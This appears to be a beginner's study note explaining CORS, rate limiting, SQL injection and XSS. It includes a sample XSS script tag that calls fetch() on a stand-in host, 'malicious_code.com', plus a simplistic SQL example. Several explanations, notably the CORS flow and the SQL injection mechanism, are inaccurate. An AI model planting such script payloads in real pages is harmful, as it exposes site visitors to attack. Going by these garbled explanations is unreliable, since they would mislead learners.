# CORS, Validation, Rate Limiting, SQL Injection, XSS Prevention

## CORS (Cross Origin Resource Sharing)
Origin in a network means the combination of port, domain name and protocol.

When talking about browsers, it is well known that browsers handle multiple connection between various servers to access and manipulate resources. This means that browsers can have multiple connection to various servers at the same time. This brings in the concern of security of resources, since temporarily stored values (like cookies) in the browser for one connection can be accessed by another connection. 

Thus, browsers maintain a strict single origin policy.

Meaning, a connection between the browser and a server with an origin is exclusive to itself and no other connection can access the connection, the resource shared between them and the memory stored inside the browser from the given connection.

This means, each connection has a separate pipeline and separate storage for stored data like cookies, etc. But sometimes, we need connection between multiple server for a single HTTP request.

Example:
Say I send a HTTP request to fetch a webpage from a server which has html elements, as well as images and other medias in it. Say the server has the HTML elements with it, but the other parts of page on another server. This creates a problem in accessing the rest of resources with a single origin connection.

The solution is CORS. CORS is when the browser relaxes its security mechanism to obtain resources from different origins. 
Essentially, what happens is:
1. Client sends a request to server, say named **server.com**.
2. Server responds to the client with the resources it currently has with it, along with a heads up saying, "The rest is with this server, say named **helper.com**".
3. The javascript inside the browser can now go to "helper.com" and say, "I need these resources, I am coming from server.com" by having a header named **"Origin"**.
4. The server.com will have a list of acceptable referrals. If server.com come under that, it will act on our request and send the resources that it have which we need. If server.com isn't in the list, it will reject our request. The header to denote whether it has acceptance or not is called **"Access-Control-Allow-Origin"**.
5. Now the browser checks where the origin of A matches the allow-origin of B. If they match, browsers lets the javascript of the browser to accept that, if not, it will reject it.

The whole point of doing this is to make sure one server can't have access to another server's connection with browser unless the second browser allows it. Then it is up to the browser to decide whether or not it can accept or not.


## Rate Limiting
A HTTP request/response cycle looks like this:
- The client sends a HTTP request to the server.
- The server reads the request, the resource it needs, makes the logical calculationg and gets back to the request.
- It will send a positive or negative response.
- The client will receive the response.

This shows that a server will take certain amount of computation and time to consider our HTTP request.

What if we misuse this? What if we send large amount of request from a single client such that the server gets too busy to respond to us, thereby slowing down its response to respond to other people's request, or slowing down in general? This can harm the performance of the server.

The solution is rate limiting. This is simply restricting the client's number of request allowed to be made to a given amount for a given amount of time.

## SQL Injection and XSS Injection

Lets talk about vulnerabilities of server through user's inputs.

Frontend, for the most part is interacting with the user and collecting their input to act accordingly. 

The user clicks a button, we collect their information to do a certain thing. The user hovers over something, we act on it.

Likewise, we also collect data in the form of text from the user. That stems a point of vulnerability to the server since the piece of text can be an executable code. If not handled carefully, it can harm our server or database.

## SQL Injection
Say we collect details of the user. Say the password they give us is "TRUE". We store it in our database. The next time they ask for their details, we search for database like 
```sql
SELECT * FROM names
where password = TRUE
```
This means it will return us all the passwords from the database! This causes a huge point of concern.

## XSS (Cross Site Scripting)
Say we have a form in the website. We ask the user to send a piece of text in it. Let's say the user sends us a piece of executable code, like 
```html
<script>
    fetch("https://malicious_code.com");
</script>
```
If we take this piece of text as it is and store it in our server, this stands as executable and starts to download malicious code. This is a huge concern!

In both the cases of SQL injection and XSS, the problem is when we consider the user's input as objects rather than string. 